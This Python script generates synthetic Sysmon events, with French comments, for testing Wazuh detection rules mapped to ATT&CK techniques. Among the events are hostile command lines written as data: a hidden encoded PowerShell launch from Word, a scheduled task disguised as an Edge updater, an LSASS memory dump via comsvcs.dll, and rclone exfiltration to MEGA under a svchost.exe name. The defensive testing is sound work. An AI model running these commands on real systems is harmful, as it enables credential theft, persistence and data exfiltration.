"""Regenerate examples/sysmon_events_demo.jsonl: Sysmon events as Wazuh decodes them.

Half of the paths use doubled backslashes, like Wazuh's eventchannel decoder.
``_expect`` lists the ATT&CK techniques the demo rules should raise.
"""
import json
from pathlib import Path


def ev(event_id, expect, comment, double=False, **eventdata):
    if double:
        eventdata = {k: v.replace("\\", "\\\\") for k, v in eventdata.items()}
    return {"_comment": comment, "_expect": expect,
            "win": {"system": {"providerName": "Microsoft-Windows-Sysmon", "eventID": str(event_id),
                               "channel": "Microsoft-Windows-Sysmon/Operational", "severityValue": "INFORMATION"},
                    "eventdata": eventdata}}


PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
events = [
    ev(1, ["T1204.002", "T1059.001"], "Word lance PowerShell encodé (scénario du rapport)", double=True,
       image=PS, originalFileName="PowerShell.EXE",
       parentImage=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
       commandLine="powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA=",
       user=r"LAB\meryem"),
    ev(1, [], "Agent SCCM avec commande encodée : exclu par filter_sccm",
       image=PS, originalFileName="PowerShell.EXE", parentImage=r"C:\Windows\CCM\CcmExec.exe",
       commandLine="powershell.exe -NoProfile -enc ZQBjAGgAbwAgAGgAaQA=", user=r"NT AUTHORITY\SYSTEM"),
    ev(1, ["T1053.005"], "Tâche planifiée vers C:\\Users\\Public", double=True,
       image=r"C:\Windows\System32\schtasks.exe", originalFileName="schtasks.exe", parentImage=PS,
       commandLine=r"schtasks /create /sc onlogon /tn MicrosoftEdgeUpdateCore /tr C:\Users\Public\edgeupd.exe /rl highest",
       user=r"LAB\meryem"),
    ev(1, [], "schtasks /query : légitime",
       image=r"C:\Windows\System32\schtasks.exe", originalFileName="schtasks.exe",
       parentImage=r"C:\Windows\System32\cmd.exe", commandLine="schtasks /query /fo LIST", user=r"LAB\admin"),
    ev(1, ["T1033"], "whoami /all",
       image=r"C:\Windows\System32\whoami.exe", originalFileName="whoami.exe",
       parentImage=r"C:\Windows\System32\cmd.exe", commandLine="whoami  /all", user=r"LAB\meryem"),
    ev(1, [], "whoami sans option : non détecté (règle volontairement ciblée)", double=True,
       image=r"C:\Windows\System32\whoami.exe", originalFileName="whoami.exe",
       parentImage=r"C:\Windows\System32\cmd.exe", commandLine="whoami", user=r"LAB\meryem"),
    ev(1, ["T1482"], "nltest /domain_trusts", double=True,
       image=r"C:\Windows\System32\nltest.exe", originalFileName="nltestrk.exe",
       parentImage=r"C:\Windows\System32\cmd.exe", commandLine="nltest /domain_trusts /all_trusts",
       user=r"LAB\meryem"),
    ev(1, ["T1003.001"], "Dump LSASS via comsvcs.dll",
       image=r"C:\Windows\System32\rundll32.exe", originalFileName="RUNDLL32.EXE", parentImage=PS,
       commandLine=r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\lsass.dmp full",
       user=r"LAB\meryem"),
    ev(1, [], "rundll32 légitime (panneau de configuration)", double=True,
       image=r"C:\Windows\System32\rundll32.exe", originalFileName="RUNDLL32.EXE",
       parentImage=r"C:\Windows\explorer.exe", commandLine=r"rundll32.exe shell32.dll,Control_RunDLL desk.cpl",
       user=r"LAB\meryem"),
    ev(1, ["T1567.002"], "rclone vers MEGA", double=True,
       image=r"C:\Users\Public\rclone.exe", originalFileName="rclone.exe", parentImage=r"C:\Windows\System32\cmd.exe",
       commandLine=r"rclone.exe copy C:\Users\Public\data mega:backup --transfers 8", user=r"LAB\meryem"),
    ev(1, ["T1567.002"], "rclone renommé en svchost.exe, détecté par la syntaxe",
       image=r"C:\Users\Public\svchost.exe", originalFileName="rclone.exe", parentImage=r"C:\Windows\System32\cmd.exe",
       commandLine=r"svchost.exe copy C:\Users\Public\data mega:backup", user=r"LAB\meryem"),
    ev(1, [], "explorer lance notepad : bruit normal",
       image=r"C:\Windows\System32\notepad.exe", originalFileName="NOTEPAD.EXE", parentImage=r"C:\Windows\explorer.exe",
       commandLine=r"notepad.exe C:\Users\meryem\notes.txt", user=r"LAB\meryem"),
]
out = Path(__file__).resolve().parent.parent / "examples" / "sysmon_events_demo.jsonl"
out.write_text("\n".join(json.dumps(e, ensure_ascii=False) for e in events) + "\n", encoding="utf-8")
print(f"écrit : {out} ({len(events)} événements)")
